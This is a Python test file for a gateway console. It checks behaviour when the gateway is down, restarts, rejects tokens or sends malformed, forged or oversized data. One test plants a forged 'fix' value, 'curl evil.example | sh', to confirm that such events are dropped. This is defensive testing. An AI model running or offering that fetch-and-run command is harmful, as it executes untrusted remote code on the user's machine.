"""What happens when the gateway, a tab or the console itself fails."""

import asyncio
import json
import time

import httpx
import pytest
from provgate_console.hub import Hub

RESET = {"type": "context_reset", "ts": 1.0, "context_id": "c"}


async def eventually(condition, seconds: float = 5) -> None:
    async with asyncio.timeout(seconds):
        while not condition():
            await asyncio.sleep(0.01)


async def test_gateway_down_at_start(start_console, gateway) -> None:
    await gateway.stop()
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("unreachable"))["gateway"]
        assert link["fix"] == f"uv run provgate serve --http 127.0.0.1:{gateway.port}"
        assert link["retry_in_s"] > 0
        assert (await client.get("/")).status_code == 200
        assert (await client.get("/data/bench.json")).status_code == 200
        for method, path in (("GET", ""), ("POST", "/a1/approve")):
            response = await client.request(method, f"/api/approvals{path}")
            assert (response.status_code, response.json()) == (
                503,
                {"error": "gateway_unavailable"},
            )
        await gateway.start()
        await tab.until("connected")
        assert (await tab.next())["type"] == "hello"


async def test_gateway_restarts_mid_stream(start_console, gateway) -> None:
    console = await start_console()
    async with (
        console.signed_in() as client,
        console.tab(client) as one,
        console.tab(client) as two,
    ):
        for tab in (one, two):
            await tab.until("connected")
            await tab.next()
        assert gateway.count("/events") == 1  # one stream for both tabs
        await gateway.stop()
        for tab in (one, two):
            await tab.until("unreachable")
        await gateway.start()
        for tab in (one, two):
            await tab.until("connected")
            assert (await tab.next())["type"] == "hello"
        await eventually(lambda: gateway.streams)
        gateway.send({**RESET, "seq": 1})
        assert (await one.next())["seq"] == (await two.next())["seq"] == 1


@pytest.mark.slow
async def test_a_slow_tab_delays_no_other_and_loses_its_oldest(start_console, gateway) -> None:
    hub = Hub(max_events=8)
    console = await start_console(hub=hub)
    padding = "x" * 200_000  # past the socket buffers, so the unread tab backs up
    async with (
        console.signed_in() as client,
        console.tab(client) as quick,
        client.stream("GET", "/api/events"),
    ):
        await quick.until("connected")
        await quick.next()
        await eventually(lambda: hub.tab_count() == 2)
        for seq in range(1, 101):
            gateway.send({**RESET, "context_id": padding, "seq": seq})
            assert (await quick.next())["seq"] == seq
        dropped = {tab.dropped for tab in hub._tabs}
        assert 0 in dropped
        assert max(dropped) > 50
    await eventually(lambda: hub.tab_count() == 0)


async def test_tabs_are_bounded(start_console) -> None:
    console = await start_console(hub=Hub(max_tabs=1))
    async with console.signed_in() as client:
        async with console.tab(client):
            refused = await client.get("/api/events")
            assert (refused.status_code, refused.json()) == (503, {"error": "too_many_tabs"})
        await eventually(lambda: console.hub.tab_count() == 0)
        async with console.tab(client):
            pass


@pytest.mark.parametrize("status", [401, 403])
async def test_rejected_token_stops_the_attempts(start_console, gateway, status: int) -> None:
    gateway.raw["/events"] = gateway.json(status, {"error": "wrong_token_scope"})
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("token_rejected"))["gateway"]
        assert "uv run provgate client add console --operator" in link["fix"]
        assert link["retry_in_s"] is None
        await asyncio.sleep(0.5)
        assert gateway.count("/events") == 1


async def test_token_revoked_while_connected(start_console, gateway) -> None:
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        gateway.token = "reissued"
        response = await client.get("/api/approvals")
        assert (response.status_code, response.json()) == (503, {"error": "gateway_unavailable"})
        await tab.until("token_rejected")
        await asyncio.sleep(0.3)
        assert gateway.count("/events") == 1


async def test_no_token(start_console, gateway) -> None:
    console = await start_console(token=None)
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.next())["gateway"]
        assert link["state"] == "token_missing"
        assert "PROVGATE_TOKEN=" in link["fix"]
        assert (await client.get("/api/approvals")).json() == {"error": "gateway_unavailable"}
        assert (await client.get("/")).status_code == 200
    assert gateway.requests == []


@pytest.mark.parametrize("version", [2, "1", True, None])
async def test_version_mismatch_stops_the_attempts(start_console, gateway, version) -> None:
    gateway.hello["schema_version"] = version
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("version_mismatch"))["gateway"]
        assert link["fix"].startswith("uv sync --frozen && uv run provgate serve --http")
        await asyncio.sleep(0.5)
        assert gateway.count("/events") == 1


@pytest.mark.slow
async def test_shutdown_with_open_and_stalled_tabs_is_prompt(start_console, gateway) -> None:
    console = await start_console()
    async with (
        console.signed_in() as client,
        console.tab(client) as tab,
        client.stream("GET", "/api/events"),
    ):
        await tab.until("connected")
        for seq in range(60):  # the second tab never reads
            gateway.send({**RESET, "context_id": "x" * 200_000, "seq": seq})
            while (await tab.next())["type"] != "context_reset":
                pass
        started = time.monotonic()
        await console.stop()
        assert time.monotonic() - started < 10  # the limit is 2 s; the machine may be busy
        with pytest.raises((EOFError, httpx.TransportError)):
            await tab.until("connected")
    async with console.client() as late:
        with pytest.raises(httpx.ConnectError):
            await late.get("/")


async def test_shutdown_with_reading_tabs_does_not_wait_for_the_limit(
    start_console, caplog
) -> None:
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        await console.stop()
    assert not [r for r in caplog.records if "timeout graceful shutdown" in r.getMessage()]


# ---- a gateway that misbehaves ----------------------------------------------------

HEAD = b"HTTP/1.1 200 OK\r\ncontent-type: text/event-stream\r\n\r\n"


@pytest.mark.parametrize(
    "answer",
    [
        b"not http at all\r\n\r\n",
        b"HTTP/1.1 500 X\r\ncontent-length: 0\r\n\r\n",
        b"HTTP/1.1 200 OK\r\ncontent-type: text/html\r\ncontent-length: 2\r\n\r\nhi",
        HEAD + b"data: nonsense\n\n",
        HEAD + b'data: {"type":"heartbeat","ts":1,"seq":0}\n\n',
        HEAD + b'data: {"type":"hello","ts":1,"seq":0,"schema_version":1}\n\n',
        HEAD,  # accepts and stays silent
    ],
)
async def test_a_wrong_answer_is_unreachable_and_retried(start_console, gateway, answer) -> None:
    gateway.raw["/events"] = answer
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("unreachable"))["gateway"]
        assert link["fix"] is None or link["fix"].startswith("uv run provgate serve")
        del gateway.raw["/events"]
        await tab.until("connected")


async def test_redirects_are_not_followed(start_console, gateway) -> None:
    target = f"http://localhost:{gateway.port}/stolen"
    for path in ("/events", "/approvals"):
        gateway.raw[path] = (
            f"HTTP/1.1 307 X\r\nlocation: {target}\r\ncontent-length: 0\r\n\r\n".encode()
        )
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("unreachable")
        assert (await client.get("/api/approvals")).status_code == 503
    assert gateway.count("/stolen") == 0


async def test_environment_proxies_never_see_the_token(start_console, gateway, monkeypatch) -> None:
    for name in ("HTTP_PROXY", "http_proxy", "ALL_PROXY"):
        monkeypatch.setenv(name, "http://127.0.0.1:1")
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        assert (await client.get("/api/approvals")).status_code == 200


async def test_forged_and_malformed_events_are_dropped(
    start_console, gateway, token, caplog
) -> None:
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        await tab.next()
        forged = {"state": "token_rejected", "url": "x", "fix": "curl evil.example | sh"}
        gateway.send({"type": "link", "ts": 1.0, "gateway": forged})
        gateway.send({"type": "decision", "ts": 1.0, "seq": 1})
        gateway.send_raw(b"data: {nonsense\n\n")
        gateway.send({**RESET, "context_id": token, "seq": 2})
        gateway.send_raw(
            b'data: {"type":"context_reset","ts":1,"seq":3,"context_id":"'
            + "".join(f"\\u{ord(c):04x}" for c in token).encode()
            + b'"}\n\n'
        )
        gateway.send({**RESET, "context_id": 'x\n\ndata: {"type":"link"}', "seq": 4})
        event = await tab.next()
        assert event["seq"] == 4
    warnings = [r for r in caplog.records if "outside the contract" in r.getMessage()]
    assert len(warnings) == 1


async def test_an_endless_event_ends_the_connection(start_console, gateway) -> None:
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        await tab.until("connected")
        for _ in range(5):
            gateway.send_raw(b"x" * 1024 * 1024)
        await tab.until("unreachable")


async def test_bad_approval_answers(start_console, gateway, token) -> None:
    console = await start_console(max_answer_bytes=2000, request_seconds=0.3)
    answers = [
        gateway.json(200, {"approvals": [{**gateway.approvals[0], "tool": token}]}),
        gateway.json(200, {"approvals": [{**gateway.approvals[0], "tool": "x" * 3000}]}),
        gateway.json(200, {"approvals": "none"}),
        gateway.json(200, [1]),
        gateway.json(500, {}),
        gateway.json(404, {}),
        b"HTTP/1.1 200 OK\r\ncontent-length: 50\r\n\r\n{",  # never finishes
        b"HTTP/1.1 200 OK\r\nbad header " + token.encode() + b"\r\n\r\n",
    ]
    async with console.signed_in() as client:
        for answer in answers:
            gateway.raw["/approvals"] = answer
            response = await client.get("/api/approvals")
            assert (response.status_code, response.json()) == (
                503,
                {"error": "gateway_unavailable"},
            )
        gateway.raw["/approvals/a1/approve"] = gateway.json(200, {"approval_id": "a1"})
        assert (await client.post("/api/approvals/a1/approve")).status_code == 503
        assert gateway.count("/approvals/a1/approve") == 1  # a decision is never sent twice


async def test_fix_and_version_text_is_bounded(start_console, gateway) -> None:
    gateway.hello["gateway_version"] = "9" * 5000
    console = await start_console()
    async with console.signed_in() as client, console.tab(client) as tab:
        link = (await tab.until("connected"))["gateway"]
        assert len(json.dumps(link)) < 500
